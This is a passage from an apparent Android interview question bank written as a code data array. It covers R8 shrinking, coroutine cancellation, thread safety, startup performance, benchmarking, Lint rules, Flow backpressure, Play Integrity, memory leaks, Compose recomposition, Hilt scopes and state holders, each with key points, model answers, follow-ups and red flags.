- **Reflection** is invisible to static analysis: anything reached only via \`Class.forName\`, JNI, or a reflective serializer (Gson, Moshi reflection adapter) needs explicit rules. Libraries like Retrofit and Room ship their own consumer rules; your own reflectively-serialized models are the usual gap — codegen serializers (kotlinx.serialization, Moshi codegen) avoid most of it.
- **Debugging release crashes**: each R8 run produces \`build/outputs/mapping/<variant>/mapping.txt\`. Archive it per release; use \`retrace\` to de-obfuscate stack traces, or upload it to Play Console / Crashlytics so crashes are de-obfuscated automatically. Reproduce locally with the release build type (or a debuggable variant with minify on), and use \`-printusage\` / \`-whyareyoukeeping\` to see what R8 removed or kept.
- **Obfuscation is not security**: it raises the cost of reading decompiled code; secrets in the APK remain extractable.`,
    answer: `- R8 replaced ProGuard inside AGP: one pass that shrinks from entry points, optimizes, renames and dexes; full mode (default since AGP 8.0) keeps less implicitly
- Reflection (Gson models, \`Class.forName\`) is invisible to it, so \`-keep\`/\`@Keep\` or consumer rules must say otherwise
- Archive \`mapping.txt\` per release; feed it to \`retrace\`, Play Console or Crashlytics to read obfuscated stacks`,
    followUp: `**Follow-up:** What does \`-keepclassmembers\` do vs \`-keep\`?
> \`-keep\` preserves the class AND its members. \`-keepclassmembers\` preserves members of a class but still allows the class itself to be removed if unused. Use \`-keepclassmembers\` for serialization fields to avoid accidental class removal.

**Follow-up:** A crash only reproduces in the release build, never in debug. Where do you start?
> Retrace the stack against that build's \`mapping.txt\`, then assume R8 stripped or renamed something reached by reflection — check rules around serialized models first, and use \`-whyareyoukeeping\` / \`-printusage\` to confirm.

**Follow-up:** What does R8 full mode change, and how do you debug release-only crashes?`,
    redFlags: `- Adds \`-keep class ** { *; }\` to "fix" crashes — disables all R8 shrinking
- Publishes a library without \`consumer-rules.pro\`, pushing its keep-rule work onto every consuming app
- Treats obfuscation as a security control for API keys or secrets
- Does not archive \`mapping.txt\`, leaving production crashes unreadable`,
  },
  {
    id: 'tech-112',
    type: 'technical',
    num: 112,
    difficulty: 'H',
    star: true,
    section: 'Concurrency',
    title: 'How does coroutine cancellation work internally?',
    tags: [ 'coroutines', 'cancellation', 'advanced', 'internals', 'structured-concurrency' ],
    related: [ 'tech-13', 'tech-14', 'tech-107' ],
    keyPoints: `- Coroutine cancellation is **cooperative**: a coroutine is only cancelled at **suspension points**. A CPU-bound loop with no \`suspend\` calls will run to completion even after its scope is cancelled.
- **Mechanism**: \`job.cancel()\` sets the job's state to \`Cancelling\` and throws \`CancellationException\` at the next suspension point inside the coroutine. \`CancellationException\` is special — it does NOT propagate to parent coroutines (unlike other exceptions which cancel the whole scope under a regular \`Job\`).
- **Checking cancellation in tight loops**: \`ensureActive()\` (throws if cancelled) or \`yield()\` (suspends briefly, checks cancellation, lets other coroutines run).
- **\`withContext(NonCancellable)\`**: runs a block even after cancellation — for cleanup that must complete (DB close, analytics flush).
- **Never swallow \`CancellationException\`**: catching it and not rethrowing breaks structured concurrency — the coroutine silently keeps running after its scope is cancelled.

\`\`\`kotlin
// Uncooperative — never actually cancels:
launch { while (true) { compute() } }  // no suspension point

// Cooperative:
launch { while (isActive) { ensureActive(); compute() } }

// Guaranteed cleanup after cancellation:
launch {
    try { doWork() }
    finally { withContext(NonCancellable) { db.close() } }
}

// WRONG — swallowing cancellation:
try { delay(1000) } catch (e: CancellationException) { /* ignore */ }  // breaks cancellation
\`\`\``,
    answer: `- Assume cancellation is only a request — long CPU work must check for it explicitly
- Put must-run cleanup in \`finally\`, wrapped in \`NonCancellable\` if it has to suspend
- Rethrow \`CancellationException\` wherever you catch broadly`,
    followUp: `**Follow-up:** What happens to sibling coroutines when one throws a non-cancellation exception?
> Under a regular \`Job\`, the exception cancels the parent, which then cancels all siblings. Under \`SupervisorJob\`, sibling failure is isolated — the parent and siblings continue. Use \`supervisorScope {}\` for independent child tasks.

**Follow-up:** What does cooperative mean for a loop that never calls a suspend function, and what are the pitfalls?`,
    redFlags: `- Wraps suspend calls in \`runCatching { }\` or \`catch (e: Exception)\` and swallows cancellation by accident
- Doesn't use \`ensureActive()\` in CPU-bound work`,
  },
  {
    id: 'tech-113',
    type: 'technical',
    num: 113,
    difficulty: 'H',
    star: false,
    section: 'Concurrency',
    title: 'How do you write thread-safe code on Android?',
    tags: [ 'threading', 'thread-safety', 'mutex', 'race-conditions', 'concurrency' ],
    related: [ 'tech-13', 'tech-14', 'tech-112' ],
    keyPoints: `- Race conditions occur when multiple threads access shared mutable state without synchronization.
- **Common Android race patterns:**
  - Writing a \`var\` from multiple coroutines — reads and writes aren't atomic
  - Non-atomic check-then-act: \`if (cache == null) cache = compute()\` from two threads
  - \`ArrayList\` modified from background threads (not thread-safe)
  - ViewModel state updated from both main thread and background coroutine
- **Solutions:**
  - \`Mutex\` (coroutine-aware): \`mutex.withLock { }\` — **suspends** (not blocks) while waiting. Correct choice inside coroutines.
  - \`synchronized\` / \`@Synchronized\`: JVM monitor lock — **blocks the thread**. Dangerous on \`Dispatchers.Main\` or a single-threaded dispatcher.
  - \`AtomicInteger\`, \`AtomicReference\`, \`AtomicBoolean\`: lock-free CAS operations. For simple counters and references only.
  - \`ConcurrentHashMap\`: thread-safe map with per-segment locking.
  - \`StateFlow\` on a single dispatcher: confine all mutations to one dispatcher (\`Dispatchers.Default\`) — no lock needed if only one writer.

\`\`\`kotlin
// Wrong — race on count:
class Counter { var count = 0 }

// Right with coroutines:
class Counter {
    private val mutex = Mutex()
    private var count = 0
    suspend fun increment() = mutex.withLock { count++ }
    suspend fun get() = mutex.withLock { count }
}
\`\`\``,
    answer: `- Shared mutable state is the root: \`var\` writes, check-then-act, \`ArrayList\` touched from threads
- \`Mutex.withLock { }\` suspends instead of blocking, which makes it the coroutine-correct guard
- \`synchronized\` blocks the thread, risky on Main; atoms fit counters, \`ConcurrentHashMap\` fits maps`,
    followUp: `**Follow-up:** Is a coroutine \`Mutex\` reentrant?
> No. Calling \`mutex.withLock { }\` again from inside a block that already holds the same \`Mutex\` suspends forever — a self-deadlock — whereas \`synchronized\` is reentrant. Keep the locked section small and never call back into code that takes the same lock.

**Asked as: How do you write thread-safe code in Android? Explain \`Mutex\`, \`AtomicReference\`, and common race condition patterns.**`,
    redFlags: `- Uses \`synchronized\` inside a \`Dispatchers.Main\` coroutine
- Accesses a \`HashMap\` from multiple threads
- Thinks \`val\` makes an object thread-safe (the reference is immutable; the object may not be)`,
  },
  {
    id: 'tech-114',
    type: 'technical',
    num: 114,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'How do you optimize app startup?',
    tags: [ 'performance', 'startup', 'app-startup', 'cold-start', 'baseline-profile' ],
    related: [ 'tech-34', 'tech-110', 'tech-35', 'tech-63', 'tech-146' ],
    keyPoints: `- **Launch types:**
  - **Cold start**: process doesn't exist → fork → class loading → \`Application.onCreate()\` → \`Activity.onCreate()\` → first frame drawn. Most expensive. Target < 500ms.
  - **Warm start**: process alive, Activity destroyed → recreate Activity → first frame. Medium cost.
  - **Hot start**: process alive, Activity in backstack → \`onRestart()\`. Cheapest.
- **Common cold start bottlenecks:**
  - Heavy synchronous work in \`Application.onCreate()\` — blocking the main thread
  - Many libraries using \`ContentProvider\` for auto-initialization (each ContentProvider starts before \`Application.onCreate()\`)
  - Large classes not yet compiled to native (JIT cold path)
- **App Startup library**: replaces N separate ContentProviders with one shared \`InitializationProvider\`. Each library implements \`Initializer<T>\`, declares dependencies, and the framework initializes them in order — drastically reducing ContentProvider overhead.
- **Key optimizations:**
  1. Move non-critical init out of \`Application.onCreate()\` to lazy/background
  2. Use Baseline Profiles to pre-compile hot startup code
  3. Use App Startup library to consolidate ContentProvider overhead
  4. Add \`androidx.tracing.Trace.beginSection()\` / \`endSection()\` around startup work to identify hotspots in Android Studio Profiler
- **Measuring**: \`adb shell am start-activity -W\` for TotalTime. Macrobenchmark with \`StartupTimingMetric\` for automated regression detection. Call \`reportFullyDrawn()\` once real content is on screen so time-to-full-display is measured, not just the first frame; Android Studio Profiler and Perfetto show where the time goes.`,
    answer: `- Optimize cold start first — warm and hot starts are subsets of it
- Keep the main thread before the first frame for work the first screen needs; defer or background the rest
- Measure with a reproducible benchmark before and after each change, and gate regressions in CI`,
    followUp: `**Follow-up:** A library auto-initializes through App Startup but you want it lazy. How?
> Remove its entry from the merged manifest — keep \`InitializationProvider\` with \`tools:node="merge"\` and mark that initializer's \`<meta-data>\` \`tools:node="remove"\` — then call \`AppInitializer.getInstance(context).initializeComponent(TheInitializer::class.java)\` at the point the feature is first needed.`,
    redFlags: `- Does all SDK initialization synchronously in \`Application.onCreate()\`
- Makes network calls or heavy DI graph construction on the main thread during launch
- Tunes startup by feel, never measuring it with tooling`,
  },
  {
    id: 'tech-115',
    type: 'technical',
    num: 115,
    difficulty: 'H',
    star: false,
    section: 'Performance & Security',
    title: 'Macrobenchmark vs Microbenchmark: what does each measure?',
    tags: [ 'macrobenchmark', 'performance', 'benchmarking', 'testing', 'startup' ],
    related: [ 'tech-34', 'tech-114', 'tech-110' ],
    keyPoints: `- **Macrobenchmark**: measures whole-app, user-facing performance from outside the app process — startup time, scrolling jank, interaction latency. Runs on a real device.
- **vs Microbenchmark** (\`androidx.benchmark\`): Microbenchmark measures isolated code (a DAO query, a sorting algorithm) inside the app process. Macrobenchmark measures end-to-end user flows.
- **Key APIs:**
  - \`MacrobenchmarkRule\` + \`@Test\`
  - \`benchmarkRule.measureRepeated(packageName, metrics, startupMode, iterations) { ... }\`
  - \`StartupMode.COLD / WARM / HOT\`
  - \`metrics\`: \`StartupTimingMetric()\`, \`FrameTimingMetric()\`, \`TraceSectionMetric("label")\`
  - UI interaction: \`pressHome()\`, \`startActivityAndWait()\`, \`device.findObject(...).scroll(...)\`

\`\`\`kotlin
@Test fun coldStartup() = benchmarkRule.measureRepeated(
    packageName = "com.example.app",
    metrics = listOf(StartupTimingMetric()),
    startupMode = StartupMode.COLD,
    iterations = 5
) {
    pressHome()
    startActivityAndWait()
}
\`\`\`

- Requires a \`benchmark\` build variant — runs against a **non-debuggable, profileable** build for accurate results. Results are reported in Android Studio and as JSON.
- Can also generate Baseline Profiles via \`BaselineProfileRule\`.`,
    answer: `- It measures the app from another process on a real device: launch time, scroll jank, interactions
- Microbenchmark (\`androidx.benchmark\`) instead times isolated code inside the process
- Needs a profileable, non-debuggable \`benchmark\` variant; see \`measureRepeated\`, \`StartupMode.COLD\``,
    followUp: `**Follow-up:** Why can't you run Macrobenchmark against a debuggable build?
> Debuggable builds have JIT overhead, extra validations, and aren't eligible for ART profile-guided compilation. Results are artificially slower and don't represent production behavior.

**Follow-up:** How does Jetpack Macrobenchmark differ from Microbenchmark in what it measures?`,
    redFlags: `- Uses \`System.currentTimeMillis()\` to measure startup
- Tries to run benchmarks in a debug build`,
  },
  {
    id: 'tech-116',
    type: 'technical',
    num: 116,
    difficulty: 'H',
    star: true,
    section: 'Engineering',
    title: 'How do you write a custom Lint rule?',
    tags: [ 'lint', 'custom-lint', 'static-analysis', 'code-quality', 'build' ],
    related: [ 'tech-84', 'tech-111' ],
    keyPoints: `- Android Lint is extensible — you can write project-specific rules (e.g., "never use \`GlobalScope\`", "all \`Toast\` calls must use extension function", "don't call \`Log.d\` in release").
- **Structure:**
  1. Create a separate module (\`:lint-checks\`) with \`compileOnly("com.android.tools.lint:lint-api:...")\`
  2. Write a \`Detector\` subclass implementing the relevant \`Scanner\` interface (\`SourceCodeScanner\`, \`XmlScanner\`, \`ResourceFolderScanner\`)
  3. Define an \`Issue\` with ID, severity, category, and explanation
  4. Register issues in an \`IssueRegistry\` subclass
  5. App module: \`lintChecks(project(":lint-checks"))\`

\`\`\`kotlin
class GlobalScopeDetector : Detector(), SourceCodeScanner {
    companion object {
        val ISSUE = Issue.create(
            id = "GlobalScopeUsage",
            briefDescription = "Avoid GlobalScope",
            explanation = "Use viewModelScope or lifecycleScope instead.",
            category = Category.CORRECTNESS,
            severity = Severity.ERROR,
            implementation = Implementation(GlobalScopeDetector::class.java,
                                            Scope.JAVA_FILE_SCOPE)
        )
    }
    override fun getApplicableReferenceNames() = listOf("GlobalScope")
    override fun visitReference(context: JavaContext, ref: UReferenceExpression, el: PsiElement) {
        context.report(ISSUE, ref, context.getLocation(ref), "Avoid GlobalScope")
    }
}
\`\`\`

- **Testing**: use \`LintDetectorTest\` from \`lint-tests\`. Write JUnit tests with inline source strings and assert expected \`LintResult\` — warnings at specific lines.`,
    answer: `- Lives in its own \`:lint-checks\` module with \`compileOnly\` lint-api; app adds \`lintChecks(project(...))\`
- A \`Detector\` implements a scanner (\`SourceCodeScanner\`, \`XmlScanner\`) and reports an \`Issue\`
- \`IssueRegistry\` lists the issues; prove the rule with \`LintDetectorTest\` asserting \`LintResult\``,
    followUp: `**Follow-up:** How do you suppress a custom Lint warning on a specific call site?
> \`@SuppressLint("GlobalScopeUsage")\` on the element, or \`// noinspection GlobalScopeUsage\` comment above the line. Both suppress by Issue ID.`,
    redFlags: `- Enforces code patterns only through code review, never tooling`,
  },
  {
    id: 'tech-117',
    type: 'technical',
    num: 117,
    difficulty: 'H',
    star: true,
    section: 'Kotlin',
    title: 'How does Flow handle backpressure?',
    tags: [ 'flow', 'coroutines', 'cold-stream', 'backpressure', 'advanced' ],
    related: [ 'tech-136', 'tech-91', 'tech-112', 'tech-140' ],
    keyPoints: `- **Cold Flow**: each \`collect {}\` call starts the producer from scratch in the same coroutine. The producer and collector are in the same call stack — producer suspends at each \`emit()\` until the collector processes it. This is **built-in backpressure**: producer can never outrun consumer.
- **\`buffer(capacity, onBufferOverflow)\`**: decouples producer and consumer into separate coroutines with a channel between them. The producer runs ahead up to \`capacity\`; with the default \`BufferOverflow.SUSPEND\` it still suspends once the buffer is full, so backpressure is loosened, not removed. \`DROP_OLDEST\` / \`DROP_LATEST\` trade that suspension for data loss. \`flowOn\` inserts the same kind of channel when it changes dispatcher.
- **\`conflate()\`**: shorthand for \`buffer(CONFLATED)\` — producer runs freely; if collector is busy, intermediate values are dropped and only the latest is delivered. Use when only the most recent state matters (UI rendering).
- **\`collectLatest {}\`**: starts a new block for each emission, cancelling the previous invocation. Use for search — new query cancels the in-flight processing of the old one.
- **Upstream cancellation**: when the collector's scope cancels, \`CancellationException\` propagates upstream into the flow builder's \`emit()\`. The producer should use \`finally {}\` for cleanup.
- **Hot flows differ**: a \`SharedFlow\` producer is not on the collector's call stack, so backpressure is whatever the config says — \`replay\` + \`extraBufferCapacity\` size the buffer, and \`onBufferOverflow\` picks suspend (the default; a slow subscriber then stalls \`emit\` for everyone) or drop. \`StateFlow\` is always conflated: slow collectors simply skip to the newest value.

\`\`\`kotlin
// Built-in backpressure — producer waits for consumer:
flow { repeat(1000) { emit(it) } }.collect { delay(100) }  // producer waits

// Decouple with buffer:
flow { repeat(1000) { emit(it) } }.buffer(50).collect { delay(100) }  // producer fills buffer

// Only latest matters:
flow { repeat(1000) { emit(it) } }.conflate().collect { delay(100) }  // skips most

// Cancel stale processing:
searchQuery.collectLatest { query -> delay(300); search(query) }  // cancels old on new query
\`\`\``,
    answer: `- Cold: \`emit()\` suspends until the collector finishes; \`buffer(n)\` lets the producer run ahead until the buffer fills
- \`conflate()\` delivers only the newest to a busy collector; \`collectLatest\` cancels stale blocks
- Hot \`SharedFlow\` backpressure is its buffer config (\`onBufferOverflow\`); cancellation flows upstream into \`emit()\``,
    followUp: `**Follow-up:** What happens if you \`collect\` a cold Flow from two coroutines simultaneously?
> Each \`collect\` gets an independent producer — the flow runs twice, completely separately. For shared execution (one producer, many consumers), use \`shareIn()\` to convert to a \`SharedFlow\`.

**Asked as: How does Flow handle backpressure? Explain cold-stream suspension, \`buffer\`, \`conflate\`, \`collectLatest\`, and how hot flows differ.**`,
    redFlags: `- Thinks cold Flow has SharedFlow's sharing semantics
- Claims hot \`SharedFlow\` "has no backpressure" — with the default \`SUSPEND\` policy a full buffer suspends the emitter
- Adds \`buffer()\` to every cold Flow by reflex, removing the natural backpressure instead of choosing it
- Confuses \`conflate()\` (drop intermediates) with \`collectLatest\` (cancel previous processing)`,
  },
  {
    id: 'tech-118',
    type: 'technical',
    num: 118,
    difficulty: 'H',
    star: false,
    section: 'Performance & Security',
    title: 'What is the Play Integrity API, and what are its limits?',
    tags: [ 'security', 'play-integrity', 'root-detection', 'tampering', 'attestation' ],
    related: [ 'tech-37', 'tech-164', 'tech-42' ],
    keyPoints: `- **Play Integrity API** (replaced SafetyNet Attestation): lets an app ask Google to attest that it runs on a genuine Android device, with an unmodified app binary, installed from the Play Store.
- **Verdict payload contains:**
  - \`deviceIntegrity\`: hardware attestation level (\`MEETS_STRONG_INTEGRITY\` = hardware-backed, hardest to spoof)
  - \`appIntegrity\`: signing certificate matches Play Store record
  - \`accountDetails\`: Play license for the app
- **Correct flow** (server-side verification is mandatory):
  1. App generates a one-time nonce
  2. Calls Integrity API → receives signed token
  3. Sends token to YOUR backend
  4. Backend calls Google's API to verify → receives verdict JSON
  5. Backend grants/denies access based on verdict
- **Client-side root detection** (layered, defense-in-depth):
  - Check for \`su\` binary in known paths
  - Check for Magisk/SuperSU/Zygisk packages installed
  - \`RootBeer\` library: aggregates many checks
  - These are all bypassable by Magisk DenyList, LSPosed — treat as signal, not guarantee
- **Play Integrity** \`MEETS_STRONG_INTEGRITY\` (hardware attestation) is significantly harder to bypass — requires a compromised TEE/bootloader.`,
    answer: `- Play Integrity replaced SafetyNet Attestation; it attests genuine device, unmodified binary, Play install
- Verdict fields: \`deviceIntegrity\` level, \`appIntegrity\` signature match, \`accountDetails\` license
- Verify the token server-side against a one-time nonce; \`MEETS_STRONG_INTEGRITY\` is hardware-backed`,
    followUp: `**Follow-up:** What are the privacy considerations of Play Integrity?
> Requests are tied to the Google account. Avoid storing full verdict payloads long-term. Don't silently deny service for \`MEETS_BASIC_INTEGRITY\` failures without clear user communication — many legitimate users on custom ROMs would be affected.

**Follow-up:** How would you implement root and tamper detection with Play Integrity?`,
    redFlags: `- Relies solely on client-side \`su\` binary checks (trivially bypassed)
- Verifies the integrity token on the client (defeats the purpose — token must go to YOUR server)`,
  },
  {
    id: 'tech-119',
    type: 'technical',
    num: 119,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'How does LeakCanary detect memory leaks?',
    tags: [ 'memory-leak', 'leakcanary', 'heap-dump', 'performance', 'gc' ],
    related: [ 'tech-9', 'tech-34', 'tech-98', 'tech-99' ],
    keyPoints: `- A memory leak is an object the GC cannot collect because something still holds a reference to it — even though the app no longer needs it.
- **Most common Android leak patterns:**
  - **Static field holding Activity/View**: \`companion object { var ctx: Context }\` — Activity can't be GC'd as long as the process lives
  - **Anonymous inner class**: holds an implicit \`this\` reference to the outer Activity/Fragment
  - **Handler + delayed message**: message holds handler → handler (inner class) holds Activity
  - **Listener not unregistered**: \`LocationManager\`, \`SensorManager\`, \`BroadcastReceiver\` registered but never removed in \`onPause\`/\`onDestroy\`
  - **ViewModel holding Activity context**: ViewModel survives config change; Activity is recreated
  - **Coroutine referencing Activity via closure**: coroutine in a leaked scope captures the Activity
- **Standard fixes**: null the view binding in \`onDestroyView\`, unregister listeners in the matching teardown callback, keep only the application context in anything long-lived
- **LeakCanary detection**: watches objects that should be GC'd (Activities, Fragments, ViewModels) after destruction. Wraps them in a \`WeakReference\`. After 5s, triggers GC. If the WeakReference's referent is still non-null → heap dump → parses the shortest reference path from a GC root to the leaking object → shows it in a human-readable notification.
- **Heap dump analysis** beyond LeakCanary: Android Studio Profiler → "Capture heap dump", or \`Memory Analyzer Tool (MAT)\` for deep retained-size analysis.`,
    answer: `- Run LeakCanary on every debug build so leaks surface during development, not in production
- Fix leaks at the owner: whoever registers or captures must release at the matching lifecycle event
- Judge severity by retained size, not by the number of leak reports`,
    followUp: `**Follow-up:** What's the difference between shallow size and retained size in a heap dump?
> **Shallow size**: the memory consumed by the object itself (its fields only). **Retained size**: the total memory that would be freed if this object were GC'd — includes all objects exclusively reachable through it. Retained size identifies the real impact of a leak.

**Follow-up:** How do memory leaks happen with static references, and which patterns should you know?`,
    redFlags: `- Stores Activity context in a singleton or companion object
- Doesn't unregister listeners in \`onPause\`/\`onDestroy\`
- Treats every LeakCanary report as noise and never reads the reference chain`,
  },
  {
    id: 'tech-120',
    type: 'technical',
    num: 120,
    difficulty: 'H',
    star: true,
    section: 'Jetpack',
    title: 'How do you cut unnecessary recomposition in Compose?',
    tags: [ 'compose', 'performance', 'recomposition', 'stability', 'remember', 'advanced' ],
    related: [ 'tech-108', 'tech-138', 'tech-198', 'tech-92' ],
    keyPoints: `- **Read state as late and as low as possible**: a recompose scope is invalidated by the reads it performs, so pass a lambda (\`() -> Float\`) or a \`State\` down instead of the value, and read it in the child that needs it.
- **Defer reads past composition**: for values that change every frame (scroll offset, animation), read them in the layout or draw phase — \`Modifier.offset { IntOffset(0, scroll.value) }\`, \`Modifier.graphicsLayer { alpha = a.value }\`, \`drawBehind {}\` — so only layout/draw re-runs, not composition.
- **\`derivedStateOf\`**: when a derived value changes less often than its inputs (\`listState.firstVisibleItemIndex > 0\`), wrap it so readers recompose only when the result flips (tech-92).
- **Stable parameters**: the compiler infers \`List\`/\`Map\` interfaces, classes with plain \`var\` properties and classes from modules not compiled with the Compose compiler as unstable. Use \`kotlinx.collections.immutable\` (\`ImmutableList\`), \`@Immutable\`/\`@Stable\` on UI models you control, or a stability configuration file for third-party types.
- **Strong skipping changed the lambda advice**: with strong skipping (default since the Kotlin 2.0.20 Compose compiler) lambdas created in a composable are memoized automatically, keyed on their captures, and unstable params are compared by identity. Manual \`remember { { ... } }\` around lambdas is now mostly noise; it still matters on projects that opted out (tech-198).
- **Identity in lazy lists**: give \`items(list, key = { it.id })\` stable keys so moves don't recompose every row, and \`contentType\` so row compositions are reused across types correctly.
- **\`remember\` semantics**: caches a value in the slot table for this call site; re-computes only when its keys change; lost when the call leaves composition and on Activity recreation — \`rememberSaveable\` for that.
- **Avoid backwards writes**: writing to state you already read in the same composition schedules another recomposition — an infinite loop in the worst case.

\`\`\`kotlin
// Recomposes the whole Header on every scroll pixel:
Header(offset = scrollState.value)

// Only the layout phase of the Box re-runs:
@Composable fun Header(offset: () -> Int) {
    Box(Modifier.offset { IntOffset(0, -offset() / 2) }) { /* ... */ }
}
Header(offset = { scrollState.value })
\`\`\``,
    answer: `- Read state late and low: pass lambdas/\`State\`, and defer per-frame reads into layout/draw modifiers
- Use \`derivedStateOf\` for coarse results, stable keys in lazy lists, and immutable/annotated UI models
- Under strong skipping (default since Kotlin 2.0.20) lambdas are auto-remembered — manual \`remember\` around them is mostly noise`,
    followUp: `**Follow-up:** Why does \`Modifier.offset { }\` beat \`Modifier.offset(x.dp)\` for an animated value?
> The lambda form is read during the layout phase, so a changing value only re-runs placement. The value form is read during composition, so every frame recomposes the caller and rebuilds the modifier chain.

**Follow-up:** Beyond stability, which code-level techniques cut recomposition, such as deferred state reads?`,
    redFlags: `- Passes a raw per-frame value (scroll offset, animation fraction) down the tree as a parameter
- Still wraps every lambda in \`remember\` by reflex without knowing strong skipping already memoizes them
- Uses a \`LazyColumn\` without item keys and wonders why inserting at the top recomposes every row`,
  },
  {
    id: 'tech-130',
    type: 'technical',
    num: 130,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'What is the difference between Activity, Fragment, and Composable lifecycle management?',
    tags: [ 'lifecycle', 'compose', 'fragment' ],
    related: [ 'tech-53', 'tech-67' ],
    keyPoints: `- Activity: OS entry point, full lifecycle (onCreate/onStart/onResume/onPause/onStop/onDestroy)
- Fragment: tied to Activity lifecycle but has parallel lifecycle; onDestroyView destroys view but instance lives
- Composable: composition-based; lifecycle = enter/leave composition; managed by Compose runtime
- Composable uses LaunchedEffect/DisposableEffect instead of lifecycle callbacks`,
    answer: `- Activity: the OS entry point with the canonical onCreate→onDestroy chain
- Fragment: parallel lifecycle on top; \`onDestroyView\` drops views while the instance lives on
- Composable: lifecycle = entering/leaving composition; \`LaunchedEffect\`/\`DisposableEffect\` do cleanup`,
    redFlags: `- Tries to manage composable with Activity callbacks`,
  },
  {
    id: 'tech-132',
    type: 'technical',
    num: 132,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'Is a domain layer (use cases) worth it on Android?',
    tags: [ 'walmart', 'architecture', 'clean-architecture', 'palo-alto' ],
    related: [ 'tech-46', 'tech-74', 'tech-157' ],
    keyPoints: `- For: beyond the textbook reuse/testability case (tech-45), a domain layer decouples ViewModels from repository shape — repositories can be split, merged or re-cached without touching presentation code
- Against: boilerplate (one class per operation), pass-through mappers, slows simple CRUD screens
- Senior take: use cases earn their place for multi-step orchestration (checkout pricing rules, offline sync policy), not one-line repo delegation`,
    answer: `- Make the domain layer optional per feature, not a project-wide mandate
- Add a use case the moment logic spans repositories or is shared by screens; skip it for one-line delegation
- Say the cost out loud in the interview — the all-or-nothing answer is the weak one`,
    followUp: `**Follow-up:** Where does mapping live?
> At layer boundaries; DTOs never leak past the data layer, domain models never carry Retrofit/Room annotations

**Follow-up:** Argue both sides: when does a domain layer pay off, and when is it overkill?

**Asked as: Is the domain layer (use cases) in Clean Architecture worth it on Android? Argue both sides.**`,
    redFlags: `- All-or-nothing stance with no cost acknowledgment
- Lets Room entities reach the UI layer`,
  },
  {
    id: 'tech-134',
    type: 'technical',
    num: 134,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'How do Hilt components and scopes work?',
    tags: [ 'walmart', 'hilt', 'dagger', 'dependency-injection', 'di', 'advanced' ],
    related: [ 'tech-102', 'tech-75', 'tech-155', 'tech-25', 'tech-51' ],
    keyPoints: `- SingletonComponent (app) → ActivityRetainedComponent (survives config change) → two child branches: ViewModelComponent (one per @HiltViewModel) and ActivityComponent → FragmentComponent → ViewComponent — ViewModelComponent is a sibling of ActivityComponent under ActivityRetainedComponent, not a link between them
- Scopes: @Singleton, @ActivityRetainedScoped, @ViewModelScoped, @ActivityScoped, @FragmentScoped — a binding is injectable only where its scope is visible
- Lifetime examples: \`@Singleton\` = one instance for the whole app process; \`@ActivityScoped\` = one per Activity instance, recreated on every configuration change; \`@ActivityRetainedScoped\` survives that recreation
- Entry annotations: \`@HiltAndroidApp\` on the \`Application\` triggers codegen and creates the \`SingletonComponent\` (required); \`@AndroidEntryPoint\` enables field injection in Activities/Fragments/Views/Services; \`@HiltViewModel\` lets a ViewModel use an \`@Inject\` constructor inside \`ViewModelComponent\`; \`@Module\` + \`@InstallIn(XComponent::class)\` contributes bindings to a component
- Wrong-scope failures: @ActivityScoped dependency into a ViewModel = compile error; heavy cache @ActivityScoped leaks per rotation; @Singleton holding a Context must hold only the application context
`,
    answer: `- Default to unscoped; add the narrowest scope whose lifetime matches the state you need to share
- Anything a ViewModel consumes must be bound at \`ViewModelComponent\` or an ancestor of it
- If a \`@Singleton\` needs a \`Context\`, it gets \`@ApplicationContext\` — nothing else`,
    followUp: `**Follow-up:** What does @ViewModelScoped give you over @Singleton?
> Instance shared within one ViewModel's graph, recreated with the VM — right lifetime for per-screen use-case state

**Follow-up:** What breaks when you put things in the wrong component of the hierarchy, and how does scoping prevent it?`,
    redFlags: `- Tries to inject \`@ActivityContext\` into a \`@Singleton\` and "fixes" the compile error by passing the Activity in manually
- Marks everything \`@Singleton\` "to be safe", turning per-screen state into process-wide state
- Treats scopes as a sharing knob only, ignoring that they define lifetime`,
  },
  {
    id: 'tech-136',
    type: 'technical',
    num: 136,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'LiveData vs StateFlow vs SharedFlow: when do you use each?',
    tags: [ 'walmart', 'flow', 'stateflow', 'livedata', 'jetpack', 'coroutines', 'state', 'viewmodel', 'architecture' ],
    related: [ 'tech-140', 'tech-117', 'tech-89', 'tech-155', 'tech-108', 'tech-17', 'tech-23', 'tech-209' ],
    keyPoints: `- StateFlow: hot, always-has-value, conflated — state semantics, the default for UiState in Kotlin-first code
- SharedFlow: hot, configurable replay/buffer — event semantics (one-shot events with replay 0 + buffer)
- LiveData: lifecycle-aware out of the box, Java-friendly; fine for legacy XML screens but no operators, main-thread bound
- Plain \`Flow\`: cold and lazy — each collector runs its own pipeline; the right shape for repository/data pipelines, turned hot at the ViewModel edge
- Collect stateFlow with repeatOnLifecycle(STARTED) so background work stops
- Expose a private \`MutableStateFlow\` as \`StateFlow\` via \`asStateFlow()\` so callers can't mutate it
`,
    answer: `- Screen state → \`StateFlow\`; fire-once effects → \`SharedFlow\`/\`Channel\`; data pipelines → cold \`Flow\`
- Keep \`LiveData\` only where Java or legacy XML binding forces it; don't start new code on it
- Whatever you pick, collect it lifecycle-aware so a backgrounded screen stops working`,
    followUp: `**Follow-up:** Why \`stateIn(scope, WhileSubscribed(5000), initial)\`?
> Survives rotation without refetch, stops upstream when UI leaves, conflates rapid emissions

**Follow-up:** What happens if you collect a \`SharedFlow\` with replay=0 and the event was emitted before collection started?
> The subscriber misses it — SharedFlow with no replay doesn't cache. This is intentional for fire-once events.

**Follow-up:** How do you pick LiveData, StateFlow or SharedFlow per use case, and how do you justify the choice?`,
    redFlags: `- Uses LiveData + coroutines everywhere with no migration rationale
- Collects flows in lifecycleScope without repeatOnLifecycle
- Exposes \`MutableLiveData\`/\`MutableStateFlow\` publicly from the ViewModel
- Uses \`SharedFlow\` for UI state and loses the current-value guarantee
- Uses \`LiveData\` inside a repository`,
  },
  {
    id: 'tech-138',
    type: 'technical',
    num: 138,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'A Compose screen janks while scrolling. How do you find the cause?',
    tags: [ 'walmart', 'compose', 'performance', 'jetpack', 'state', 'profiling' ],
    related: [ 'tech-108', 'tech-120', 'tech-198', 'tech-92', 'tech-35', 'tech-115' ],
